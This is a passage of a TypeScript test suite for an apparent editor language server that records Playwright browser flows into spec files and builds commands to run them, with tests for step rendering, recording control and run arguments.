      'tests/between.spec.ts',
      ["import { test } from '@playwright/test';", '', "test('recorded flow', async ({ page }) => {});", '', ''].join(
        '\n',
      ),
    );
    const between = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/between.spec.ts'),
      steps,
      line: 3,
      character: 0,
      imports: 'separate',
    })) as RenderStepsResult;
    expect(between.code.split('\n')[0]).toBe("test('recorded flow 2', async ({ page }) => {");
    expect(between.code).toContain("  await page.getByRole('button', { name: 'Pay now' }).click();");
    expect(between.importEdit).toBeNull();

    await openHere('tests/empty.spec.ts', '');
    const empty = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/empty.spec.ts'),
      steps,
      line: 0,
      character: 0,
      imports: 'separate',
    })) as RenderStepsResult;
    expect(empty.code.split('\n')[0]).toBe("test('recorded flow', async ({ page }) => {");
    // A recording's own title the file holds already takes a number.
    const titled = toStepsDocument(buildSession([goto('https://shop.test/checkout'), payNow], 1), { title: 'pays' });
    await openHere(
      'tests/titled.spec.ts',
      "import { test } from '@playwright/test';\n\ntest('pays', async () => {});\n\n",
    );
    const again = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/titled.spec.ts'),
      steps: titled,
      line: 3,
      character: 0,
      imports: 'separate',
    })) as RenderStepsResult;
    expect(again.code.split('\n')[0]).toBe("test('pays 2', async ({ page }) => {");
    expect(empty.importEdit?.newText).toContain("import { test } from '@playwright/test';");
  });

  test('renders steps without the imports the open file has, nor a page object the test declares already', async () => {
    const text = [
      "import { test } from '@playwright/test';",
      'import {',
      '  CheckoutPage,',
      '} from "tests/pages/checkout.page.ts"',
      "test('pays', async ({ page }) => {",
      '  const checkoutPage = new CheckoutPage(page);',
      '',
      '});',
    ].join('\n');
    await openHere('tests/declared.spec.ts', text);
    const rendered = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/declared.spec.ts'),
      steps: toStepsDocument(buildSession([goto('https://shop.test/checkout'), pay('https://shop.test/checkout')], 1)),
      line: 6,
      character: 0,
      imports: 'separate',
    })) as RenderStepsResult;
    expect(rendered.importEdit).toBeNull();
    expect(rendered.code).toBe("await page.goto('/checkout');\nawait checkoutPage.pay('');");
  });

  test('writes paths only when the flow was recorded on the baseURL’s origin', async () => {
    const elsewhere = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/checkout.spec.ts'),
      steps: toStepsDocument(buildSession([goto('https://staging.shop.test/cart')], 1)),
    })) as RenderStepsResult;
    expect(elsewhere.code).toContain("await page.goto('https://staging.shop.test/cart');");
    const onBase = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/checkout.spec.ts'),
      steps: toStepsDocument(buildSession([goto('https://shop.test/cart')], 1)),
    })) as RenderStepsResult;
    expect(onBase.code).toContain("await page.goto('/cart');");
    expect(optionsRead).toContain(path.join(dir, 'playwright.config.ts'));
  });

  test('records into a file through the launcher: the block, pause and resume, and Stop', async () => {
    const text = ["import { test } from '@playwright/test';", "test('pays', async ({ page }) => {", '', '});', ''].join(
      '\n',
    );
    await openHere('tests/recorded.spec.ts', text);
    const result = (await recorder.sendRequest('piwi/record', {
      uri: uri('tests/recorded.spec.ts'),
      line: 2,
      character: 0,
      into: 'steps',
      startUrl: '/checkout',
      language: 'fr',
    })) as RecordResult;
    expect(result).toMatchObject({ ok: true, placement: { line: 2, newLine: false, indent: '  ' } });
    const launcher = launchers[launchers.length - 1]!;
    expect(launcher.cwd).toBe(dir);
    const start = launcher.sent[0] as { type: 'start'; request: LaunchRequest };
    expect(start.request).toMatchObject({
      startUrl: 'https://shop.test/checkout',
      settings: { file: 'recorded.spec.ts', testIdAttribute: null },
      language: { code: 'fr', messages: { a: { message: 'A' } } },
    });

    const count = updates.length;
    launcher.events.message({ type: 'started' });
    launcher.events.message({
      type: 'event',
      event: {
        kind: 'navigate',
        target: null,
        value: 'https://shop.test/checkout',
        checked: null,
        inputType: null,
        isPasswordField: false,
        pageUrl: 'https://shop.test/checkout',
        timestamp: Date.now(),
      },
    });
    const latest = await waitFor(() => (updates.length >= count + 2 ? updates[updates.length - 1] : undefined));
    expect(latest).toMatchObject({
      sessionId: result.sessionId,
      uri: uri('tests/recorded.spec.ts'),
      into: 'steps',
      state: 'recording',
      code: "await page.goto('/checkout');",
    });

    await recorder.sendRequest('piwi/recordingCommand', { sessionId: result.sessionId, command: 'pause' });
    await recorder.sendRequest('piwi/recordingCommand', { sessionId: result.sessionId, command: 'resume' });
    await waitFor(() => (updates.length >= count + 4 ? true : undefined));
    expect(updates[count + 2]).toMatchObject({ state: 'paused', code: "await page.goto('/checkout');" });
    expect(updates[count + 3]).toMatchObject({ state: 'recording', code: "await page.goto('/checkout');" });

    const stopping = recorder.sendRequest('piwi/stopRecording', { sessionId: result.sessionId });
    await waitFor(() =>
      updates.some((u) => u.sessionId === result.sessionId && u.state === 'stopped') ? true : undefined,
    );
    expect(launcher.sent.map((m) => m.type)).toEqual(['start', 'pause', 'pause', 'stop']);
    launcher.events.exit(0, null);
    expect(await stopping).toBeNull();
  });

  test('a new test between the lines of a file; closing the file stops its recording', async () => {
    const text = "import { test } from '@playwright/test';\n\n";
    await openHere('tests/closing.spec.ts', text);
    const result = (await recorder.sendRequest('piwi/record', {
      uri: uri('tests/closing.spec.ts'),
      line: 1,
      character: 0,
      into: 'test',
    })) as RecordResult;
    expect(result).toMatchObject({ ok: true, placement: { line: 1, newLine: false, indent: '' } });
    const launcher = launchers[launchers.length - 1]!;
    launcher.events.message({ type: 'started' });
    await recorder.sendNotification('textDocument/didClose', { textDocument: { uri: uri('tests/closing.spec.ts') } });
    const last = await waitFor(() => updates.find((u) => u.sessionId === result.sessionId && u.state === 'stopped'));
    expect(last.message).toBe('The file was closed: the recording stopped.');
    expect(last.code).toBe("test('recorded flow', async ({ page }) => {\n});");
  });

  test('a file outside every Playwright config cannot be recorded into', async () => {
    const outside = (await recorder.sendRequest('piwi/record', {
      uri: pathToFileURL(path.join(os.tmpdir(), 'nowhere.spec.ts')).href,
      line: 0,
      character: 0,
      into: 'file',
    })) as RecordResult;
    expect(outside).toEqual({
      ok: false,
      message: 'No Playwright config holds this file: open the folder of its playwright.config.ts.',
    });
  });
});

describe('a test the instance does not know yet', () => {
  /** A recorded test below the one the spec holds as saved, in the open file: Playwright runs the file once saved. */
  const RECORDED = [
    "import { test } from '@playwright/test';",
    '',
    "test('pays', async ({ page }) => {});",
    '',
    "test('recorded', async ({ page }) => {",
    "  await page.goto('/checkout');",
    "  await page.getByRole('button', { name: 'Pay now' }).click();",
    '});',
    '',
  ].join('\n');

  let repo = '';
  let local: MessageConnection;
  let stopLocal: () => void;
  const notices: Notice[] = [];
  const specUri = () => pathToFileURL(path.join(repo, 'tests/checkout.spec.ts')).href;
  const at = (line: number) =>
    local.sendRequest('piwi/testAt', { uri: specUri(), line, character: 0 }) as Promise<TestAtResult>;
  const runArgs = (args: Partial<RunTestsArgs>) =>
    local.sendRequest('piwi/runArgs', { uri: specUri(), testIds: [], ...args }) as Promise<RunCommand | null>;

  beforeAll(async () => {
    repo = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'piwi-editor-local-')));
    execFileSync('git', ['init', '-q', '-b', 'main'], { cwd: repo, stdio: 'ignore' });
    fs.writeFileSync(path.join(repo, 'playwright.config.ts'), 'export default {};\n');
    fs.mkdirSync(path.join(repo, 'tests'));
    fs.writeFileSync(path.join(repo, 'tests/checkout.spec.ts'), SPEC);
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    // No instance: nothing names one.
    stopLocal = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
    });
    local = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    local.onNotification('piwi/notice', (n: Notice) => {
      notices.push(n);
    });
    local.listen();
    await local.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(repo).href, name: 'shop' }],
    });
    await local.sendNotification('initialized', {});
    await waitFor(async () => {
      const s = (await local.sendRequest('piwi/status')) as StatusResult;
      return s.contexts.length ? s : undefined;
    });
  });

  afterAll(() => {
    stopLocal?.();
    local?.dispose();
    fs.rmSync(repo, { recursive: true, force: true });
  });

  test('is found by its location in the text as it stands, and run there', async () => {
    await local.sendNotification('textDocument/didOpen', {
      textDocument: { uri: specUri(), languageId: 'typescript', version: 1, text: RECORDED },
    });
    // A spec the instance does not know: Run this spec runs every test of it by its path.
    const spec = { uri: specUri(), testIds: [], location: 'tests/checkout.spec.ts' };
    expect(await at(2)).toEqual({ test: null, spec, location: 'tests/checkout.spec.ts:3' });
    for (const line of [4, 6, 7]) {
      expect(await at(line)).toEqual({ test: null, spec, location: 'tests/checkout.spec.ts:5' });
    }
    expect(await at(1)).toEqual({ test: null, spec, location: null });
    expect(await at(8)).toEqual({ test: null, spec, location: null });

    const run = await runArgs({ locations: ['tests/checkout.spec.ts:5'] });
    expect(run).toEqual({
      cwd: repo,
      args: [`^${repo}/tests/checkout.spec.ts:5`],
      command: `npx playwright test "^${repo}/tests/checkout.spec.ts:5"`,
      env: {
        PIWI_ORIGIN: 'editor',
        PIWI_ORIGIN_REF: run?.ref,
        PIWI_RUN_CHANNEL: RECORD_CHANNEL,
        PIWI_RECORD_CHANNEL: RECORD_CHANNEL,
      },
      ref: expect.stringMatching(/^ed-[0-9a-f]{8}$/),
      name: 'checkout.spec.ts:5',
    });
    // Without a location, a test is run by its id, which needs an instance.
    expect(await runArgs({ testIds: [1] })).toBeNull();
    // A location that is not a spec under the config's folder runs nothing.
    for (const location of ['tests/missing.spec.ts:3', 'playwright.config.ts:1', '../checkout.spec.ts:3', 'x']) {
      expect(await runArgs({ locations: ['tests/checkout.spec.ts:3', location] }), location).toBeNull();
    }
  });

  test('three times: headless, without retries, and said from its exit code once it ended', async () => {
    const verify = await runArgs({
      locations: ['tests/checkout.spec.ts:5'],
      repeat: 3,
      breakpoints: [{ uri: specUri(), line: 6 }],
    });
    expect(verify).toEqual({
      cwd: repo,
      args: [`^${repo}/tests/checkout.spec.ts:5`, '--repeat-each=3', '--retries=0'],
      command: `npx playwright test "^${repo}/tests/checkout.spec.ts:5" --repeat-each=3 --retries=0`,
      // On the run channel, nobody attending it: no breakpoint, no record channel.
      env: { PIWI_ORIGIN: 'editor', PIWI_ORIGIN_REF: verify?.ref, PIWI_RUN_CHANNEL: RECORD_CHANNEL },
      ref: expect.stringMatching(/^ed-[0-9a-f]{8}$/),
      name: 'checkout.spec.ts:5 ×3',
    });
    expect(await runArgs({ locations: ['tests/checkout.spec.ts:5'], repeat: 0 })).toBeNull();

    await local.sendNotification('piwi/commandEnded', { ref: verify!.ref, exitCode: 1 });
    expect(await waitFor(() => notices[0])).toEqual({
      root: repo,
      severity: 'warning',
      message: 'Failed at least 1 of 3: tests/checkout.spec.ts:5 (exit code 1)',
    });
    // A run of each test once says nothing of its own.
    const once = await runArgs({ locations: ['tests/checkout.spec.ts:5'] });
    await local.sendNotification('piwi/commandEnded', { ref: once!.ref, exitCode: 0 });
    await new Promise((resolve) => setTimeout(resolve, 200));
    expect(notices).toHaveLength(1);
  });
});

describe('the bundle', () => {
  test('answers initialize over stdio', async (ctx) => {
    const bundle = path.join(__dirname, '..', 'dist', 'piwi-language-server.cjs');
    if (!fs.existsSync(bundle)) return ctx.skip();
    const child = spawn(process.execPath, [bundle, '--stdio'], { stdio: ['pipe', 'pipe', 'inherit'] });
    const connection = createMessageConnection(
      new StreamMessageReader(child.stdout!),
      new StreamMessageWriter(child.stdin!),
    );
    connection.listen();
    const result = (await connection.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
    })) as {
      serverInfo: { name: string };
    };
    expect(result.serverInfo.name).toBe('Piwi');
    connection.dispose();
    child.kill();
  });
});
